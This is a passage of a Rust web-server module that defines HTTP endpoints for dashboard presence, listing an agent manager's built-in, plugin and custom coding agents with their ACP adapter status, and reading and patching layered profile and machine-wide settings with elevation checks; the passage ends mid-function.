//! Misc system endpoints: agents, settings, themes, profiles, filesystem,
//! groups, docker status, system health, devices, about.

use std::collections::HashMap;
use std::sync::Arc;

use axum::{
    extract::{Extension, State},
    http::{HeaderMap, StatusCode},
    response::IntoResponse,
    Json,
};
use serde::{Deserialize, Serialize};

use super::api_error;
use super::validate_profile_name;
use super::AppState;
use crate::server::auth::AuthenticatedTokenHash;
use crate::server::auth::{handler_elevated, AuthenticatedBrowserSession};
use crate::server::principal::{authorize, Capability, Principal};
use crate::session::config::settings_schema::{
    clear_path, rewrite_plugin_sections, runtime_schema, strip_local_only, validate_patch,
    validate_patch_with, PatchRejection, Scope,
};

/// Foreground state reported by one browser dashboard. This is intentionally
/// separate from normal API traffic: background polling must not suppress a
/// phone's push notification.
#[derive(Deserialize)]
pub struct DashboardPresenceBody {
    pub active: bool,
    /// Per-window id, so several windows of one browser report independently.
    #[serde(default)]
    pub window: String,
    /// The session a focus-mode window is limited to.
    #[serde(default)]
    pub focus_session: Option<String>,
}

/// `POST /api/presence`. Record or clear one dashboard window's foreground
/// presence. The device-binding header is already attached to authenticated
/// dashboard requests. Hashing it gives each browser an ephemeral server-side
/// key without retaining the secret itself. Older clients without that header
/// fall back to their authenticated token owner.
pub async fn post_dashboard_presence(
    State(state): State<Arc<AppState>>,
    owner: Option<Extension<AuthenticatedTokenHash>>,
    headers: HeaderMap,
    Json(body): Json<DashboardPresenceBody>,
) -> StatusCode {
    let Some(Extension(owner)) = owner else {
        return StatusCode::NO_CONTENT;
    };
    let client = headers
        .get("x-aoe-device-binding")
        .and_then(|value| value.to_str().ok())
        .map(crate::server::push::sha256_token)
        .unwrap_or(owner.0);
    state.set_web_presence(
        crate::server::state::WebPresenceKey {
            client,
            window: body.window,
        },
        body.active,
        body.focus_session,
    );
    StatusCode::NO_CONTENT
}

// --- Agents ---

#[derive(Serialize)]
pub struct AgentInfo {
    pub kind: String,
    pub name: String,
    /// How copy names the agent; custom agents are named by `name`.
    pub display_name: String,
    /// A lucide icon name from the plugin that declares the agent.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub icon: Option<String>,
    pub binary: String,
    pub host_only: bool,
    /// The agent always runs in Yolo mode in a terminal session, so the wizard locks the switch on.
    pub always_yolo: bool,
    /// The same for a structured session, which can run a custom agent's own adapter instead.
    pub acp_always_yolo: bool,
    pub installed: bool,
    pub install_hint: String,
    /// True when this agent has a one-shot mode (a `oneshot_flag`), so it can
    /// be used for the smart-rename title call. The settings smart-rename agent
    /// picker filters on this together with `installed`. Always false for
    /// custom agents (no built-in one-shot contract).
    pub oneshot_capable: bool,
    /// True when this agent can run in the structured acp UI: a
    /// built-in with an ACP adapter, or a custom agent that declares a
    /// valid `agent_acp_cmd`. The web wizard reads this to decide
    /// whether a session created for the agent runs in acp or tmux.
    pub acp_capable: bool,
    /// Whether this agent's ACP adapter resolves on the host now, for the requested profile with
    /// no sandbox and no project. Relative PATH entries and a host `before_session` hook count,
    /// as for a spawn; preparation hooks (`on_create`/`on_launch`) don't. The wizard's Import
    /// tab and the usage limit banner's installed alternatives read it: both run the adapter
    /// before those hooks.
    pub acp_installed: bool,
    /// Whether a non-sandboxed structured create in the requested profile, and in the requested
    /// project when given, will accept this agent: the adapter resolves, or an
    /// `on_create`/`on_launch` hook may install it first (the profile's, or the project
    /// repository's while its trust isn't declined). The repository's `agent_detect_as` can
    /// make this true for an agent that isn't `acp_capable`.
    pub acp_create_ready: bool,
    /// True when `[acp] allowed_agents` permits this agent in the structured
    /// view. Deliberately separate from `acp_capable`, which states an intrinsic
    /// fact (an ACP adapter exists for this agent) that an operator policy does
    /// not change. Folding policy into `acp_capable` would hide a disallowed
    /// agent from the settings surfaces that enumerate this endpoint to edit
    /// per-agent structured-view defaults, which is a legitimate thing to do for
    /// an agent that is currently off the allowlist. The wizard gates its
    /// structured-view option on this in addition to `acp_capable`. See #3241.
    pub acp_allowed: bool,
    /// The ACP command a built-in agent launches in acp, e.g.
    /// `claude-agent-acp` for claude or `opencode` for opencode. This is
    /// the registry command (post `${aoe_data_dir}` substitution), which
    /// can differ from `binary`; the wizard previews it so the user sees
    /// the real launch command before starting. Omitted for custom
    /// agents, whose command values are never serialized here (see the
    /// custom-agent serialization tests below).
    #[serde(skip_serializing_if = "Option::is_none")]
    pub acp_command: Option<String>,
    /// The registry args appended to `acp_command` (e.g. `["acp"]`
    /// for opencode, `["--acp"]` for gemini). Empty when there are none
    /// or for custom agents.
    #[serde(skip_serializing_if = "Vec::is_empty")]
    pub acp_args: Vec<String>,
    /// Registry lifecycle state. Omitted while Active so the common wire
    /// shape is unchanged; the dashboard mirrors the shape in
    /// `web/src/lib/types.ts` (`AgentLifecycleInfo`) and renders a
    /// deprecated badge in the wizard picker and switch-agent modal.
    #[serde(skip_serializing_if = "crate::agents::AgentLifecycle::is_active")]
    pub lifecycle: crate::agents::AgentLifecycle,
    /// Command that installs the ACP adapter, when it is missing and known.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub acp_install_command: Option<String>,
    /// The agent has no terminal UI and runs only in Structured view: the bundled `aoe-agent`.
    #[serde(skip_serializing_if = "std::ops::Not::not")]
    pub structured_only: bool,
    /// A dev plugin's agent that `aoe serve --remote` keeps inactive; `install_hint` says why.
    /// Clients must not select it.
    #[serde(skip_serializing_if = "std::ops::Not::not")]
    pub held_by_remote: bool,
    /// The missing adapter is one aoe pins and can install itself, from the
    /// dashboard (`POST /api/acp/agents/{agent}/install`) or `aoe acp doctor --fix`.
    pub acp_installable: bool,
}

/// Rows for the agents of dev plugins that `aoe serve --remote` keeps inactive: not
/// installed, with the reason as the hint. A name already `listed` keeps its own row.
fn remote_held_agent_infos<'a>(
    registry: &crate::plugin::PluginRegistry,
    listed: impl IntoIterator<Item = &'a str>,
) -> Vec<AgentInfo> {
    crate::plugin::agent_integration::remote_held_catalog(
        registry,
        crate::agents::builtin_tool_names(),
        listed,
    )
    .iter()
    .map(|agent| AgentInfo {
        kind: "plugin".to_string(),
        name: agent.tool.to_string(),
        display_name: agent.display_name.to_string(),
        icon: agent.icon.map(str::to_owned),
        binary: aoe_plugin_api::agent_integration::launch_prefix(agent.command)
            .and_then(|(prefix, _)| prefix.last().map(|word| (*word).to_owned()))
            .unwrap_or_else(|| agent.tool.to_owned()),
        host_only: false,
        always_yolo: false,
        acp_always_yolo: false,
        installed: false,
        install_hint: crate::plugin::agent_integration::remote_held_reason(agent),
        oneshot_capable: false,
        acp_capable: false,
        acp_installed: false,
        acp_create_ready: false,
        acp_allowed: false,
        acp_command: None,
        acp_args: Vec::new(),
        lifecycle: crate::agents::AgentLifecycle::Active,
        acp_install_command: None,
        structured_only: false,
        held_by_remote: true,
        acp_installable: false,
    })
    .collect()
}

/// The bundled `aoe-agent` row, when the New Session form offers it.
fn bundled_agent_info(
    config: &crate::session::config::Config,
    policy: &crate::acp::agent_policy::AgentPolicy,
    data_dir: Option<&std::path::Path>,
    ready: impl FnOnce() -> bool,
) -> Option<AgentInfo> {
    use crate::acp::quickstart::{bundled_offered, BUNDLED_AGENT};
    if !bundled_offered(config, policy, ready) {
        return None;
    }
    let (acp_command, acp_args) = acp_command_fields(
        crate::acp::AgentRegistry::with_defaults().get(BUNDLED_AGENT),
        data_dir,
    );
    Some(AgentInfo {
        kind: "builtin".to_string(),
        name: BUNDLED_AGENT.to_string(),
        display_name: BUNDLED_AGENT.to_string(),
        icon: None,
        binary: BUNDLED_AGENT.to_string(),
        host_only: false,
        always_yolo: false,
        acp_always_yolo: false,
        installed: true,
        install_hint: String::new(),
        oneshot_capable: false,
        lifecycle: crate::agents::AgentLifecycle::Active,
        acp_capable: true,
        acp_installed: true,
        acp_create_ready: true,
        acp_allowed: true,
        acp_command,
        acp_args,
        acp_install_command: None,
        structured_only: true,
        held_by_remote: false,
        acp_installable: false,
    })
}

/// The install command for an ACP adapter, keyed on its binary name.
fn adapter_install_command(acp_command: Option<&str>) -> Option<String> {
    crate::acp::install_hints::install_hint_for(adapter_binary(acp_command)?).map(str::to_string)
}

fn adapter_binary(acp_command: Option<&str>) -> Option<&str> {
    std::path::Path::new(acp_command?).file_name()?.to_str()
}

/// Install writes the bundled adapter to its path under the app data dir, so offer it only
/// when the create launches that copy, by bare name or by that exact path.
fn install_offered(
    advertised: Option<&str>,
    launched: Option<&str>,
    data_dir: Option<&std::path::Path>,
) -> bool {
    let (Some(binary), Some(launched)) = (
        adapter_binary(advertised).filter(|b| crate::acp::adapters::is_bundled(b)),
        launched,
    ) else {
        return false;
    };
    launched == binary
        || data_dir.is_some_and(|dir| {
            let path = launched.replace("${aoe_data_dir}", &dir.to_string_lossy());
            // Path equality drops a trailing `/` or `/.`, which makes the launch fail.
            !path.ends_with(|c: char| c == '.' || std::path::is_separator(c))
                && std::path::Path::new(&path)
                    == crate::acp::adapters::installed_bin_path(dir, binary)
        })
}

/// Resolve the acp launch command + args for a built-in agent from
/// its registry spec, substituting `${aoe_data_dir}` so the preview
/// matches what `supervisor::spawn_inner` actually runs. Returns
/// `(None, [])` for agents without a registry entry.
fn acp_command_fields(
    spec: Option<&crate::acp::AgentSpec>,
    data_dir: Option<&std::path::Path>,
) -> (Option<String>, Vec<String>) {
    let substitute = |value: &str| match data_dir {
        Some(dir) if value.contains("${aoe_data_dir}") => {
            value.replace("${aoe_data_dir}", &dir.to_string_lossy())
        }
        _ => value.to_string(),
    };
    match spec {
        Some(spec) => {
            let command = substitute(&spec.command);
            let args = spec.args.iter().map(|arg| substitute(arg)).collect();
            (Some(command), args)
        }
        None => (None, Vec::new()),
    }
}

fn build_custom_agent_infos(
    custom_agents: &HashMap<String, String>,
    agent_acp_cmd: &HashMap<String, String>,
    agent_detect_as: &HashMap<String, String>,
    policy: &crate::acp::agent_policy::AgentPolicy,
) -> Vec<AgentInfo> {
    let mut entries: Vec<_> = custom_agents
        .iter()
        .filter(|(name, command)| {
            !name.trim().is_empty()
                && !command.trim().is_empty()
                && crate::agents::get_agent(name).is_none()
        })
        .map(|(name, _command)| {
            let own_adapter = agent_acp_cmd
                .get(name)
                .is_some_and(|cmd| crate::acp::AgentSpec::from_acp_cmd(name, cmd).is_ok());
            let base = crate::acp::inherited_acp_base(name, agent_detect_as);
            AgentInfo {
                lifecycle: crate::agents::AgentLifecycle::Active,
                kind: "custom".to_string(),
                name: name.clone(),
                display_name: name.clone(),
                icon: None,
                binary: name.clone(),
                host_only: false,
                always_yolo: crate::acp::runs_always_yolo(
                    name,
                    crate::session::View::Terminal,
                    agent_acp_cmd,
                    agent_detect_as,
                ),
                acp_always_yolo: crate::acp::runs_always_yolo(
                    name,
                    crate::session::View::Structured,
                    agent_acp_cmd,
                    agent_detect_as,
                ),
                installed: true,
                install_hint: "Configured custom agent".to_string(),
                oneshot_capable: false,
                acp_capable: own_adapter || base.is_some(),
                acp_allowed: policy.allows(name),
                // Set by `list_agents`, which holds the config the probe needs.
                acp_installed: false,
                acp_create_ready: false,
                // Custom agents' command values are deliberately never
                // serialized here; they can hold hostnames or secrets.
                acp_command: None,
                acp_args: Vec::new(),
                acp_install_command: None,
                structured_only: false,
                held_by_remote: false,
                acp_installable: false,
            }
        })
        .collect();
    entries.sort_by(|left, right| left.name.cmp(&right.name));
    entries
}

#[derive(Deserialize, Default)]
pub struct AgentsQuery {
    profile: Option<String>,
    /// The create's project `path`, whose repository config and hooks `acp_create_ready`
    /// then counts as that create would. CityHall uses the operator's project instead.
    path: Option<String>,
    /// A scratch create has no repository, so `path` is ignored.
    #[serde(default)]
    scratch: bool,
}

/// `GET /api/agents[?profile=&path=&scratch=]`: the agents as the profile resolves them, so
/// the wizard reads a custom agent's base from the profile it creates in.
pub async fn list_agents(
    State(state): State<Arc<AppState>>,
    axum::extract::Query(query): axum::extract::Query<AgentsQuery>,
) -> Result<Json<Vec<AgentInfo>>, axum::response::Response> {
    let _namespace = state.profile_namespace.read().await;
    let profile = match query.profile.filter(|p| !p.is_empty()) {
        Some(name) => {
            let known = state
                .canonical_metadata
                .read()
                .await
                .profiles
                .iter()
                .any(|p| p.name == name);
            if !known {
                return Err(api_error(
                    StatusCode::NOT_FOUND,
                    "profile_not_found",
                    format!("Profile '{name}' doesn't exist."),
                ));
            }
            name
        }
        None => state.served_profile().to_string(),
    };
    let (path, scratch) = (query.path, query.scratch);
    let cityhall = state.cityhall_mode;
    let served = state.served_profile().to_string();
    let result = tokio::task::spawn_blocking(move || {
        // CityHall's create launches in the operator's first registered project, whatever the
        // caller sends, so the caller's path and scratch don't apply there.
        let project = if cityhall {
            crate::session::projects::load_merged(&served)
                .ok()
                .and_then(|projects| projects.into_iter().next())
                .map(|project| std::path::PathBuf::from(project.path))
        } else {
            path.filter(|path| !path.is_empty() && !scratch)
                .map(std::path::PathBuf::from)
        };
        let config = crate::session::config::profile_config::resolve_config_or_warn(&profile);
        let custom_agents = &config.session.custom_agents;
        let agent_acp_cmd = &config.session.agent_acp_cmd;
        let agent_detect_as = &config.session.agent_detect_as;
        let tools = crate::tmux::AvailableTools::detect_with_custom_agents(&config.session);
        let available = tools.available_list();
        let acp_registry = crate::acp::AgentRegistry::with_defaults();
        // Global config, not `config` above: the allowlist is an operator
        // control and a profile override must not widen it (#3241).
        let policy = crate::acp::agent_policy::AgentPolicy::load();
        let data_dir = crate::session::get_app_dir().ok();
        let mut agents = crate::agents::listed_agents()
            .map(|a| {
                let (acp_command, acp_args) =
                    acp_command_fields(acp_registry.get(a.name), data_dir.as_deref());
                AgentInfo {
                    kind: "builtin".to_string(),
                    name: a.name.to_string(),
                    display_name: a.display_name.to_string(),
                    icon: None,
                    binary: a.resolved_binary().to_string(),
                    host_only: a.host_only,
                    always_yolo: crate::agents::is_always_yolo(a.name),
                    acp_always_yolo: crate::agents::is_always_yolo(a.name),
                    installed: available.iter().any(|s| s == a.name),
                    install_hint: a.install_hint.to_string(),
                    oneshot_capable: a.oneshot_flag.is_some(),
                    lifecycle: a.lifecycle,
                    acp_capable: acp_registry.get(a.name).is_some(),
                    acp_installed: false,
                    acp_create_ready: false,
                    acp_allowed: policy.allows(a.name),
                    acp_command,
                    acp_args,
                    acp_install_command: None,
                    structured_only: false,
                    held_by_remote: false,
                    acp_installable: false,
                }
            })
            .collect::<Vec<_>>();
        let registry = crate::plugin::registry();
        let plugin_agents = crate::plugin::agent_integration::catalog(
            &registry,
            crate::agents::builtin_tool_names(),
            custom_agents
                .iter()
                .filter(|(_, command)| !command.trim().is_empty())
                .map(|(name, _)| name.as_str()),
        );
        for integration in plugin_agents {
            // A host-owned adapter outlives the takeover: `omp acp` is still
            // registered even while a declaration provides the tool, so the row
            // keeps the adapter fields the builtin row would report. Selection
            // stays keyed on the bundled identity, not the plugin-chosen name.
            // A plugin's ACP agent reports its adapter, never its proxy.
            let paired = acp_registry.paired_agent(integration.tool);
            let adapter = paired.map(|agent| &agent.spec).or_else(|| {
                crate::plugin::bundled_agents::contains(integration.tool)
                    .then(|| acp_registry.get(integration.tool))
                    .flatten()
            });
            let (acp_command, acp_args) = acp_command_fields(adapter, data_dir.as_deref());
            let acp_capable = adapter.is_some();
            let launch = registry
                .get(integration.plugin)
                .and_then(|owner| {
                    owner
                        .manifest
                        .agent_integrations
                        .iter()
                        .find(|entry| entry.tool == integration.tool)
                })
                .and_then(|entry| entry.launch.as_ref());
            agents.push(AgentInfo {
                kind: "plugin".to_string(),
                name: integration.tool.to_string(),
                display_name: integration.display_name.to_string(),
                icon: integration.icon.map(str::to_owned),
                binary: aoe_plugin_api::agent_integration::launch_prefix(integration.command)
                    .and_then(|(prefix, _)| prefix.last().map(|word| (*word).to_owned()))
                    .unwrap_or_else(|| integration.tool.to_owned()),
                host_only: launch.is_some_and(|launch| launch.host_only),
                // A launch declaration decides this itself, matching the new-session
                // dialog. Only an agent without one inherits the built-in it aliases.
                always_yolo: match launch {
                    Some(launch) => matches!(
                        launch.yolo.as_ref(),
                        Some(aoe_plugin_api::agent_integration::AgentYoloDeclaration::Always)
                    ),
                    None => crate::acp::runs_always_yolo(
                        integration.tool,
                        crate::session::View::Terminal,
                        agent_acp_cmd,
                        agent_detect_as,
                    ),
                },
                acp_always_yolo: crate::acp::runs_always_yolo(
                    integration.tool,
                    crate::session::View::Structured,
                    agent_acp_cmd,
                    agent_detect_as,
                ),
                installed: available.iter().any(|name| name == integration.tool),
                install_hint: launch
                    .and_then(|launch| launch.install_hint.clone())
                    .unwrap_or_else(|| format!("Provided by AoE plugin {}", integration.plugin)),
                // The oneshot gate rejects a shell tail, so do not offer it here.
                oneshot_capable: launch.is_some_and(|launch| launch.oneshot_flag.is_some())
                    && aoe_plugin_api::agent_integration::direct_launch_words(integration.command)
                        .is_some(),
                acp_capable,
                acp_installed: false,
                acp_create_ready: false,
                acp_allowed: policy.allows(integration.tool),
                acp_command,
                acp_args,
                lifecycle: crate::agents::AgentLifecycle::Active,
                acp_install_command: None,
                structured_only: false,
                held_by_remote: false,
                acp_installable: false,
            });
        }
        agents.extend(build_custom_agent_infos(
            custom_agents,
            agent_acp_cmd,
            agent_detect_as,
            &policy,
        ));
        use crate::session::builder::structured::{
            adapter_installed, launched_adapter_command, preparation_hooks_apply,
        };
        let host_environment =
            crate::session::environment::resolve_host_environment_pairs(&config.environment);
        // The create resolves the repository's config over the profile's, which may re-alias
        // an agent through `agent_detect_as`.
        let create_config = project.as_deref().map(|path| {
            crate::session::config::repo_config::resolve_config_with_repo_or_warn(&profile, path)
        });
        let create_environment = create_config.as_ref().map(|config| {
            crate::session::environment::resolve_host_environment_pairs(&config.environment)
        });
        // Without a project only the profile's hooks can run, as for scratch.
        let hooks_apply = || match project.as_deref() {
            Some(path) => preparation_hooks_apply(&config.hooks, path, false, None, false),
            None => {
                preparation_hooks_apply(&config.hooks, std::path::Path::new(""), true, None, false)
            }
        };
        for agent in agents.iter_mut() {
            if agent.acp_capable {
                agent.acp_installed =
                    adapter_installed(&agent.name, &config, &host_environment, &|| false);
                if !agent.acp_installed {
                    agent.acp_install_command =
                        adapter_install_command(agent.acp_command.as_deref());
                    agent.acp_installable = install_offered(
                        agent.acp_command.as_deref(),
                        launched_adapter_command(&agent.name, &config).as_deref(),
                        data_dir.as_deref(),
                    );
                }
            }
            // Every row, since the repository may give a profile-terminal agent an ACP base.
            agent.acp_create_ready = adapter_installed(
                &agent.name,
                create_config.as_ref().unwrap_or(&config),
                create_environment.as_deref().unwrap_or(&host_environment),
                &hooks_apply,
            );
        }
        // After the adapter checks, so a held agent stays unready for a structured create too.
        let held =
            remote_held_agent_infos(&registry, agents.iter().map(|agent| agent.name.as_str()));
        agents.extend(held);
        agents.extend(bundled_agent_info(
            &config,
            &policy,
            data_dir.as_deref(),
            crate::acp::quickstart::bundled_ready_cached,
        ));
        agents
    })
    .await
    // An empty list would read as "no agents", so the client retries instead.
    .map_err(|e| {
        tracing::error!("list_agents task failed: {e}");
        api_error(
            StatusCode::INTERNAL_SERVER_ERROR,
            "internal",
            "Couldn't list the agents.",
        )
    })?;
    Ok(Json(result))
}

// --- Settings ---

#[derive(Deserialize)]
pub struct SettingsQuery {
    /// The profile settings are resolved over machine-wide. Defaults to the
    /// served profile, the one `/api/about` names.
    pub profile: Option<String>,
    /// `profile` names the profile layer explicitly, `machine` addresses the
    /// machine-wide layer alone. Any other value is refused.
    pub layer: Option<String>,
}

/// The store a settings read or write addresses.
enum SettingsLayer {
    /// A profile resolved over machine-wide settings.
    Profile(String),
    /// Machine-wide `config.toml` alone.
    Machine,
}

impl SettingsLayer {
    /// Resolve the layer a request names. The `Err` message is the 400 body.
    fn resolve(query: &SettingsQuery, served: &str) -> Result<Self, String> {
        match query.layer.as_deref() {
            Some("machine") => {
                if query.profile.is_some() {
                    return Err(
                        "`profile` cannot pick a profile when `layer=machine` addresses the \
                         machine-wide layer"
                            .to_string(),
                    );
                }
                Ok(Self::Machine)
            }
            Some("profile") => Ok(Self::Profile(requested_profile(query, served)?)),
            Some(other) => Err(format!(
                "Unknown settings layer '{other}'; expected `profile` or `machine`"
            )),
            None => Ok(Self::Profile(requested_profile(query, served)?)),
        }
    }
}

/// The profile a request names, validated before it reaches the filesystem.
fn requested_profile(query: &SettingsQuery, served: &str) -> Result<String, String> {
    match &query.profile {
        Some(name) => {
            validate_profile_name(name)?;
            Ok(name.clone())
        }
        None => Ok(served.to_string()),
    }
}

fn bad_request(message: impl Into<String>) -> axum::response::Response {
    api_error(StatusCode::BAD_REQUEST, "validation_failed", message)
}

/// `GET /api/settings` reads one settings layer. Without a query it reads the
/// served profile resolved over the machine-wide values, so a plain read and
/// a plain save always describe the same state. See #4144.
pub async fn get_settings(
    State(state): State<Arc<AppState>>,
    axum::extract::Query(query): axum::extract::Query<SettingsQuery>,
) -> axum::response::Response {
    let _namespace = state.profile_namespace.read().await;
    let served = state.served_profile();
    let profile = match SettingsLayer::resolve(&query, &served) {
        Ok(SettingsLayer::Profile(name)) => Some(name),
        Ok(SettingsLayer::Machine) => None,
        Err(message) => return bad_request(message),
    };
    // The profile layer reads as what a session actually runs with: the
    // profile's overrides resolved over the machine-wide values.
    let config_result = match profile {
        Some(name) => crate::session::resolve_config(&name),
        None => crate::session::Config::load(),
    };

    match config_result {
        Ok(config) => match serde_json::to_value(&config) {
            Ok(val) => (StatusCode::OK, Json(val)).into_response(),
            Err(e) => {
                tracing::error!(target: "http.api.system", "Settings serialization failed: {}", e);
                api_error(
                    StatusCode::INTERNAL_SERVER_ERROR,
                    "serialize_failed",
                    "Failed to serialize settings",
                )
            }
        },
        Err(e) => {
            tracing::error!(target: "http.api.system", "Settings load failed: {}", e);
            api_error(
                StatusCode::INTERNAL_SERVER_ERROR,
                "load_failed",
                "Failed to load settings",
            )
        }
    }
}

/// Route every leaf of a settings patch to the layer `GET /api/settings` reads
/// it from: the profile override where the field may be overridden, the
/// machine-wide store otherwise. Unknown fields and `plugin:<id>` leaves are
/// machine-wide, so the global-scope validation is the one that rejects them.
fn split_patch_by_layer(
    descriptors: &[crate::session::config::settings_schema::FieldDescriptor],
    body: &serde_json::Value,
) -> (serde_json::Value, serde_json::Value) {
    let mut machine = serde_json::Map::new();
    let mut profile = serde_json::Map::new();
    let Some(root) = body.as_object() else {
        return (body.clone(), serde_json::Value::Object(profile));
    };
    for (section, value) in root {
        // A non-object section (the top-level `description` string) has no
        // per-field policy, so it belongs to the machine-wide store.
        let Some(fields) = value.as_object().filter(|f| !f.is_empty()) else {
            machine.insert(section.clone(), value.clone());
            continue;
        };
        for (field, leaf) in fields {
            let overridable = descriptors
                .iter()
                .any(|d| d.section == *section && d.field == *field && d.profile_overridable);
            let target = if overridable {
                &mut profile
            } else {
                &mut machine
            };
            let section_entry = target
                .entry(section.clone())
                .or_insert_with(|| serde_json::json!({}));
            if let Some(obj) = section_entry.as_object_mut() {
                obj.insert(field.clone(), leaf.clone());
            }
        }
    }
    (
        serde_json::Value::Object(machine),
        serde_json::Value::Object(profile),
    )
}

/// A patch with no leaf left to write, whether it arrived empty or had every
/// field stripped as host-only.
fn is_empty_patch(patch: &serde_json::Value) -> bool {
    patch.as_object().is_none_or(|obj| {
        obj.values()
            .all(|v| v.as_object().is_none_or(|f| f.is_empty()))
    })
}

/// Dotted path of the first leaf in a patch, for the message that names the
/// write an elevated session is missing.
fn first_leaf(patch: &serde_json::Value) -> Option<String> {
    let (section, value) = patch.as_object()?.iter().next()?;
    match value.as_object().filter(|f| !f.is_empty()) {
        Some(fields) => fields
            .keys()
            .next()
            .map(|field| format!("{section}.{field}")),
        None => Some(section.clone()),
    }
}

/// Map a schema [`PatchRejection`] to the HTTP response shape the dashboard
/// expects. `elevation_required` mirrors the path-shape gate's 403 so the web
/// client's interceptor fires the passphrase prompt unchanged.
fn reject_response(rej: PatchRejection) -> axum::response::Response {
    let status = StatusCode::from_u16(rej.status_code()).unwrap_or(StatusCode::BAD_REQUEST);
    (
        status,
        Json(serde_json::json!({"error": rej.error_code(), "message": rej.message()})),
    )
        .into_response()
}

/// Apply a validated patch to the machine-wide store. Returns the new config
/// and whether the persisted logging config changed, so the caller can decide
/// whether to reapply the temporary runtime filters.
fn apply_machine_patch(
    patch: &serde_json::Value,
) -> anyhow::Result<(crate::session::Config, bool)> {
    crate::session::update_config(|config| -> anyhow::Result<_> {
        let mut current = serde_json::to_value(&*config)?;
        crate::session::config::settings_schema::merge_json(&mut current, patch);
        // The target editor sends the complete map, including removals.
        if let Some(targets) = patch.pointer("/logging/targets") {
            current["logging"]["targets"] = if targets.is_null() {
                serde_json::json!({})
            } else {
                targets.clone()
            };
        }
        let updated: crate::session::Config = serde_json::from_value(current)?;
        let logging_changed = config.logging.default_level != updated.logging.default_level
            || config.logging.targets != updated.logging.targets;
        *config = updated;
        Ok((config.clone(), logging_changed))
    })
    .and_then(|inner| inner)
}

/// Apply a validated patch onto a profile's sparse override object and persist
/// it. A `null` leaf clears the override (reverting to the inherited value);
/// sections are created lazily so a single-field patch never wipes its
/// siblings. `description` is a top-level string, handled the same way.
fn apply_profile_patch(
    name: &str,
    patch: &serde_json::Value,
) -> anyhow::Result<crate::session::ProfileConfig> {
    // A settings save cannot create a profile.
    crate::session::require_known_profile(name)?;
    #[cfg(test)]
    settings_write_pause(&PROFILE_PATCH_CHECKED, name);
    crate::session::update_profile_config(name, |config| {
        let mut current = serde_json::to_value(&*config)?;
        if let Some(update_obj) = patch.as_object() {
            for (key, value) in update_obj {
                match value {
                    serde_json::Value::Object(fields) => {
                        for (field, fval) in fields {
                            if fval.is_null() {
                                clear_path(&mut current, key, field);
                            } else if let Some(root) = current.as_object_mut() {
                                let section = root
                                    .entry(key.clone())
                                    .or_insert_with(|| serde_json::json!({}));
                                if let Some(sec) = section.as_object_mut() {
                                    sec.insert(field.clone(), fval.clone());
                                }
                            }
                        }
                    }
                    serde_json::Value::Null => {
                        if let Some(root) = current.as_object_mut() {
                            root.remove(key);
                        }
                    }
                    other => {
                        if let Some(root) = current.as_object_mut() {
                            root.insert(key.clone(), other.clone());
                        }
                    }
                }
            }
        }
        *config = serde_json::from_value(current)?;
        Ok(config.clone())
    })
}

/// Persist a settings patch, routing each leaf to the layer `GET /api/settings`
/// reads it from, and answer with the effective config of the layer written.
pub async fn update_settings(
    State(state): State<Arc<AppState>>,
    axum::extract::Query(query): axum::extract::Query<SettingsQuery>,
    headers: HeaderMap,
    session: Option<Extension<AuthenticatedBrowserSession>>,
    loopback: Option<Extension<Principal>>,
    body: Result<Json<serde_json::Value>, axum::extract::rejection::JsonRejection>,
) -> axum::response::Response {
    // CityHall mode exposes only the theme control, which writes through the
    // dedicated `PATCH /api/theme` endpoint; the general settings PATCH stays
    // fully closed so advanced settings cannot be reached. See #7.
    if let Some(resp) = super::cityhall_block(&state) {
        return resp;
    }
    if state.read_only {
        return super::read_only_response();
    }
    let Json(body) = match body {
        Ok(b) => b,
        Err(rej) => return rej.into_response(),
    };
    // Before the served name is read, so a rename it waits for can't leave it saving to the old name.
    let namespace = state.profile_namespace.clone().read_owned().await;
    let target = match SettingsLayer::resolve(&query, &state.served_profile()) {
        Ok(layer) => layer,
        Err(message) => return bad_request(message),
    };
    if !body.is_object() {
        return bad_request("A settings patch must be a JSON object");
    }
    // An explicit machine-wide save writes the whole body machine-wide, so a
    // profile-overridable field sets the inherited value on purpose. A save
    // addressed at a profile splits, and each leaf lands where a plain read of
    // the same layer would find it.
    let patch = match target {
        SettingsLayer::Profile(_) => split_patch_by_layer(&runtime_schema(), &body),
        SettingsLayer::Machine => (body, serde_json::json!({})),
    };
    let profile = match target {
        SettingsLayer::Profile(name) => Some(name),
        SettingsLayer::Machine => None,
    };
    save_settings_patch(
        state.clone(),
        namespace,
        profile,
        patch,
        session,
        loopback,
        WriteStamp::from_headers(&headers),
    )
    .await
}

/// Removes `telemetry.enabled` from a machine patch, dropping an emptied section. A null
/// leaf resets to the default, off.
fn take_telemetry_consent(machine: &mut serde_json::Value) -> Option<bool> {
    let root = machine.as_object_mut()?;
    let section = root.get_mut("telemetry")?.as_object_mut()?;
    let enabled = section.remove("enabled")?;
    if section.is_empty() {
        root.remove("telemetry");
    }
    Some(enabled.as_bool().unwrap_or(false))
}

/// Write the two halves of a split settings patch, `(machine, profile)`, and
/// answer with the effective config of the layer written.
async fn save_settings_patch(
    state: Arc<AppState>,
    namespace: tokio::sync::OwnedRwLockReadGuard<()>,
    profile: Option<String>,
    (mut machine, mut profile_patch): (serde_json::Value, serde_json::Value),
    session: Option<Extension<AuthenticatedBrowserSession>>,
    loopback: Option<Extension<Principal>>,
    stamp: Option<WriteStamp>,
) -> axum::response::Response {
    // Machine-wide leaves set what every profile inherits, so they are the
    // privileged half of this surface. The route-level gate cannot see which
    // layer a request writes, so the check belongs here.
    let elevated = handler_elevated(
        &state,
        session.as_deref(),
        authorize(loopback.as_deref(), Capability::SkipElevation),
    )
    .await;
    if !is_empty_patch(&machine) && !elevated {
        return reject_response(PatchRejection::NeedsElevation {
            path: first_leaf(&machine).unwrap_or_else(|| "<root>".to_string()),
            reason: "machine-wide settings change every profile".to_string(),
        });
    }
    // Strip host-execution surfaces (`local_only`: node_path, agent
    // argv/command, status-hook commands) in both halves, so a bundled or
    // echoed-back patch keeps its safe leaves and silently drops the
    // local-only ones (#1692). They can never reach disk from the web.
    strip_local_only(&mut machine);
    strip_local_only(&mut profile_patch);
    let write_profile = profile.is_some() && !is_empty_patch(&profile_patch);
    // Every remaining leaf is checked against the runtime schema (core plus
    // active-plugin `plugin:<id>` sections) in the scope of the layer it lands
    // in: unknown section/field -> 400, bad value -> 400.
    if let Err(rej) = validate_patch_with(&runtime_schema(), &machine, Scope::Global, elevated) {
        return reject_response(rej);
    }
    if write_profile {
        if let Err(rej) = validate_patch(&profile_patch, Scope::Profile, elevated) {
            return reject_response(rej);
        }
    }

